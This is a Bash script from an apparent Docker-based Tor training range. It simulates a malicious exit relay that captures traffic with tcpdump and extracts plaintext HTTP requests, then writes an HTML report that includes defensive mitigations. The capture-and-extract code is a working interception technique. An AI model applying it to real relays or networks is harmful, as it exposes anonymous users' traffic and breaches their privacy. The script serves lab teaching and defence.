#!/bin/bash
#===============================================================================
# lib/attack/sniff.sh - 出口中继流量嗅探攻击
#===============================================================================

# 依赖：需主文件定义 EVIDENCE_DIR, CAPTURE_DURATION

attack_sniff() {
    local target_relay="${1:-${ATTACK_TARGET:-tor-exitrelay}}"
    local duration="${2:-${ATTACK_DURATION:-${CAPTURE_DURATION:-60}}}"
    local timestamp=$(date +%Y%m%d_%H%M%S)
    local pcap_file="${EVIDENCE_DIR}/sniff/pcap/sniff_${target_relay}_${timestamp}.pcap"
    
    echo "[攻击场景] 出口中继流量嗅探 | 目标: ${target_relay} | 时长: ${duration}s"
    
    if ! docker ps --format '{{.Names}}' | grep -q "^${target_relay}$"; then
        echo "✗ 错误: 容器 ${target_relay} 未运行"
        docker ps --format '  - {{.Names}}' | grep "tor-" || true
        exit 1
    fi
    
    echo "[1/5] 清理环境..."
    timeout 5 docker exec --user root ${target_relay} sh -c "pkill -9 tcpdump 2>/dev/null; rm -f /tmp/capture.pcap" 2>/dev/null || true
    sleep 1
    
    echo "[2/5] 启动后台抓包..."
    docker exec --user root ${target_relay} sh -c "
        rm -f /tmp/capture.pcap
        nohup timeout $((duration + 10)) tcpdump -i any -w /tmp/capture.pcap -s 0 'port 80 or port 443' >/dev/null 2>&1 &
        sleep 1
        for i in 1 2 3 4 5; do
            if ps | grep -v grep | grep -q tcpdump; then
                echo 'ready'
                exit 0
            fi
            sleep 1
        done
        echo 'failed'
    " > /tmp/tcpdump_status 2>&1
    if grep -q "ready" /tmp/tcpdump_status; then
        echo "    ✓ tcpdump 已就绪"
        sleep 3
    else
        echo "    ! tcpdump 启动可能有问题，继续..."
    fi
    
    echo "[3/5] 生成背景流量..."
    generate_background_traffic "${duration}"
    
    echo "[4/5] 监控抓包... ${duration}秒"
    for i in $(seq 1 $duration); do
        sleep 1
        if [[ $((i % 10)) -eq 0 || $i -eq $duration ]]; then
            local size=$(docker exec --user root ${target_relay} \
                sh -c "ls -lh /tmp/capture.pcap 2>/dev/null | awk '{print \$5}'" || echo "0")
            echo "      ${i}s | 捕获: ${size}"
        fi
    done
    
    echo "[5/5] 等待流量完成并提取证据..."
    sleep 8
    docker exec --user root ${target_relay} chmod 644 /tmp/capture.pcap 2>/dev/null || true
    local final_size=$(docker exec --user root ${target_relay} stat -c%s /tmp/capture.pcap 2>/dev/null || echo "0")
    if [[ "$final_size" -lt 100 ]]; then
        echo "✗ 文件过小 (${final_size} bytes)"
        exit 1
    fi
    docker cp ${target_relay}:/tmp/capture.pcap "${pcap_file}"
    echo "✓ 抓包成功: $(du -h ${pcap_file} | cut -f1)"
    analyze_pcap "${pcap_file}" "${timestamp}" "${target_relay}"
    generate_sniff_report "sniff" "${target_relay}" "${timestamp}" "${pcap_file}" "${duration}"
}

generate_background_traffic() {
    local duration="${1:-60}"
    local clients=$(docker ps --format '{{.Names}}' | grep "^tor-client" | sort -V | head -3)
    local hss=$(docker ps --format '{{.Names}}' | grep "^tor-hs[0-9]*-web$" | sort -V | head -3)
    
    [[ -z "$clients" ]] && { echo "    ! 无客户端"; return; }
    local requests=$((duration / 4 + 1))
    [[ $requests -lt 3 ]] && requests=3
    local count=0
    
    for client in $clients; do
        local client_ip=$(docker inspect -f '{{range .NetworkSettings.Networks}}{{.IPAddress}}{{end}}' ${client} 2>/dev/null)
        [[ -z "$client_ip" ]] && continue
        local hs=$(echo "$hss" | sed -n "$((count+1))p")
        [[ -z "$hs" ]] && hs=$(echo "$hss" | head -1)
        if [[ -n "$hs" ]]; then
            local hs_num=$(echo "$hs" | sed 's/tor-hs\([0-9]*\)-web/\1/')
            echo "    - ${client} (${client_ip}) → hs${hs_num} "
            docker exec -d ${client} sh -c "
                sleep 5
                for j in \$(seq 1 ${requests}); do
                    curl -s --connect-timeout 8 --socks5-hostname ${client_ip}:9050 http://hs${hs_num}-web/ 2>/dev/null | head -c 100
                    sleep 4
                done
            " >/dev/null 2>&1
            count=$((count + 1))
        fi
    done
    echo "    ✓ 启动${count}个流量任务"
}

analyze_pcap() {
    local pcap_file="$1" timestamp="$2" target_relay="$3"
    local analysis_file="${EVIDENCE_DIR}/sniff/logs/analysis_${timestamp}.txt"
    echo "    分析流量..."
    docker exec --user root ${target_relay} sh -c "
        echo '=== Tor出口中继嗅探报告 ==='
        echo '时间: $(date)'
        echo '总包数:' \$(tcpdump -nn -r /tmp/capture.pcap 2>&1 | wc -l)
        echo '文件大小:' \$(ls -lh /tmp/capture.pcap | awk '{print \$5}')
        echo ''
        echo '=== HTTP明文证据 ==='
        tcpdump -nn -A -r /tmp/capture.pcap 2>&1 | strings | grep -E '(GET|Host:|HTTP/1\.)' | head -30
    " > "${analysis_file}" 2>/dev/null
    docker cp ${target_relay}:/tmp/capture.pcap "${pcap_file}" 2>/dev/null || true
    echo "    ✓ HTTP明文内容详见文本报告: ${analysis_file}"
}

generate_sniff_report() {
    local target="$2"
    local timestamp="$3"
    local pcap_file="$4"
    local duration="$5"
    local analysis_file="${EVIDENCE_DIR}/sniff/logs/analysis_${timestamp}.txt"
    local report_file="${EVIDENCE_DIR}/sniff/reports/attack_report_${timestamp}.html"
    local size=$(du -h "${pcap_file}" | cut -f1)
    local packet_count=$(grep "总包数:" "${analysis_file}" 2>/dev/null | awk '{print $2}' || echo "未知")
    local http_requests=$(grep -c "GET /" "${analysis_file}" 2>/dev/null || echo "0")
    local http_logs=$(grep -E "(GET|Host:)" "${analysis_file}" 2>/dev/null | head -30 | \
        sed 's/&/\&amp;/g; s/</\&lt;/g; s/>/\&gt;/g; s/$/<br>/' | tr '\n' ' ' | sed 's/<br> <br>/<br>/g')
    [[ -z "$http_logs" ]] && http_logs="[详细内容请查看文本分析文件]<br>"
    
    cat > "${report_file}" << EOF
<!DOCTYPE html>
<html lang="zh-CN">
<head>
    <meta charset="UTF-8">
    <title>Tor网络攻防演练报告 - ${timestamp}</title>
    <style>
        body { font-family: "Segoe UI", "Microsoft YaHei", Arial, sans-serif; line-height: 1.6; margin: 0; padding: 0; background: #f0f2f5; color: #333; }
        .container { max-width: 1000px; margin: 20px auto; background: white; box-shadow: 0 2px 8px rgba(0,0,0,0.1); border-radius: 8px; overflow: hidden; }
        .header { background: linear-gradient(135deg, #d32f2f 0%, #b71c1c 100%); color: white; padding: 30px; text-align: center; }
        .header h1 { margin: 0; font-size: 28px; font-weight: 600; }
        .section { padding: 25px 30px; border-bottom: 1px solid #e8e8e8; }
        .section-title { font-size: 20px; color: #d32f2f; font-weight: 600; margin-bottom: 15px; padding-left: 10px; border-left: 4px solid #d32f2f; }
        .info-grid { display: grid; grid-template-columns: repeat(auto-fit, minmax(200px, 1fr)); gap: 15px; margin: 20px 0; }
        .info-card { background: #fafafa; padding: 15px; border-radius: 6px; border-left: 3px solid #1976d2; }
        .info-card label { display: block; color: #666; font-size: 12px; margin-bottom: 5px; }
        .info-card value { display: block; font-size: 18px; font-weight: 600; color: #333; }
        .evidence-box { background: #ffebee; border: 1px solid #ef9a9a; border-radius: 6px; padding: 15px; margin: 15px 0; }
        .http-log { background: #263238; color: #aed581; font-family: "Courier New", monospace; padding: 15px; border-radius: 4px; font-size: 13px; line-height: 1.5; max-height: 400px; overflow-y: auto; white-space: pre-wrap; word-wrap: break-word; }
        .defense-list { background: #e8f5e9; border-left: 4px solid #4caf50; padding: 15px 20px; margin: 15px 0; }
        .defense-list li { margin: 8px 0; }
        .command { background: #f5f5f5; border: 1px solid #ddd; border-radius: 4px; padding: 10px 15px; font-family: "Courier New", monospace; font-size: 13px; margin: 10px 0; }
        .footer { background: #fafafa; padding: 20px 30px; text-align: center; color: #999; font-size: 12px; border-top: 1px solid #e8e8e8; }
        .badge { display: inline-block; padding: 4px 12px; border-radius: 12px; font-size: 12px; font-weight: 600; margin-right: 8px; }
        .badge-danger { background: #ffebee; color: #c62828; }
        table { width: 100%; border-collapse: collapse; margin: 15px 0; }
        th, td { padding: 12px; text-align: left; border-bottom: 1px solid #e0e0e0; }
        th { background: #fafafa; font-weight: 600; }
    </style>
</head>
<body>
<div class="container">
    <div class="header"><h1>🎯 Tor网络出口中继流量嗅探攻击报告</h1>
    <div style="margin-top: 10px; opacity: 0.9; font-size: 14px;">基于Docker的匿名网络攻防演练平台 | 生成时间: $(date '+%Y年%m月%d日 %H:%M:%S')</div></div>
    <div class="section"><div class="section-title">📋 执行摘要</div>
    <div class="info-grid">
        <div class="info-card"><label>攻击目标</label><value>${target}</value></div>
        <div class="info-card"><label>攻击时长</label><value>${duration} 秒</value></div>
        <div class="info-card"><label>捕获数据包</label><value>${packet_count} 个</value></div>
        <div class="info-card"><label>捕获HTTP明文包</label><value>${http_requests} 个</value></div>
        <div class="info-card"><label>证据文件大小</label><value>${size}</value></div>
        <div class="info-card"><label>攻击结果</label><value><span class="badge badge-danger">攻击成功</span></value></div>
    </div>
    <div class="evidence-box"><div style="color: #c62828; font-weight: 600; margin-bottom: 10px;">⚠️ 安全警示</div><p>本次演练成功演示了<strong>恶意出口中继节点</strong>对Tor匿名通信的威胁。攻击者通过控制出口中继，成功截获了本应加密的<strong>明文HTTP流量</strong>。</p></div></div>
    <div class="section"><div class="section-title">🔍 技术细节分析</div>
    <h4 style="margin-top: 20px; color: #555;">1. 攻击原理</h4><p>Tor网络采用三层加密，但在出口节点处必须解密。恶意出口中继可利用此设计缺陷，嗅探明文HTTP内容。</p>
    <h4 style="margin-top: 20px; color: #555;">2. 捕获的HTTP明文证据</h4><p>以下是从出口中继捕获的原始HTTP请求节选(详见文本分析报告)：</p><div class="http-log">${http_logs}</div>
    <h4 style="margin-top: 20px; color: #555;">3. 通信流统计</h4>
    <table><thead><tr><th>源地址</th><th>目标地址</th><th>协议</th><th>数据量</th></tr></thead>
    <tbody><tr><td>Tor客户端</td><td>${target}</td><td>Tor加密层</td><td>加密传输</td></tr>
    <tr style="background: #ffebee;"><td>${target} <span class="badge badge-danger">恶意节点</span></td><td>hs1-web (内网)</td><td>明文HTTP</td><td>${size} (已捕获)</td></tr></tbody></table></div>
    <div class="section"><div class="section-title">🛡️ 防御与缓解方案</div>
    <div class="defense-list"><ol><li><strong>强制HTTPS加密：</strong>部署HSTS，杜绝明文HTTP传输。</li><li><strong>出口节点白名单：</strong>在torrc配置中设置可信ExitNodes。</li><li><strong>流量填充：</strong>使用固定速率发送数据包，对抗时序分析。</li><li><strong>多跳代理叠加：</strong>Tor之外增加VPN层，双重加密保护。</li><li><strong>出口审计：</strong>对中继节点进行KYC认证和流量监控。</li></ol></div></div>
    <div class="section"><div class="section-title">📁 原始证据索引</div>
    <div class="command">原始PCAP文件: ${pcap_file}<br>文本分析报告: ${analysis_file}<br><br>查看命令:<br>docker exec ${target} tcpdump -nn -r /tmp/capture.pcap</div>
    <p style="margin-top: 15px; color: #666; font-size: 13px;"><strong>注：</strong>PCAP文件采用Linux SLL2格式，需使用容器内tcpdump 4.99+版本读取。</p></div>
    <div class="footer"><p><strong>Tor-Lab 网络靶场平台</strong> | 基于Docker的匿名网络攻防演练系统</p><p style="margin-top: 8px; font-size: 11px; color: #aaa;">本报告仅供网络安全教学研究使用 | 实验环境：私有隔离网络</p></div>
</div>
</body>
</html>
EOF
    echo ""; echo "=========================================="
    echo "✓ 攻击演练完成 - 专业报告已生成"
    echo "=========================================="
    echo "HTML报告: file://${PWD}/${report_file}"
    echo "文本分析: ${analysis_file}"
    echo "原始证据: ${pcap_file}"
    echo ""; echo "关键指标:"
    echo "  - 捕获数据包: ${packet_count} 个"
    echo "  - 捕获HTTP明文包: ${http_requests} 个"
    echo ""; echo "查看报告: firefox ${report_file}"
    echo "=========================================="
}
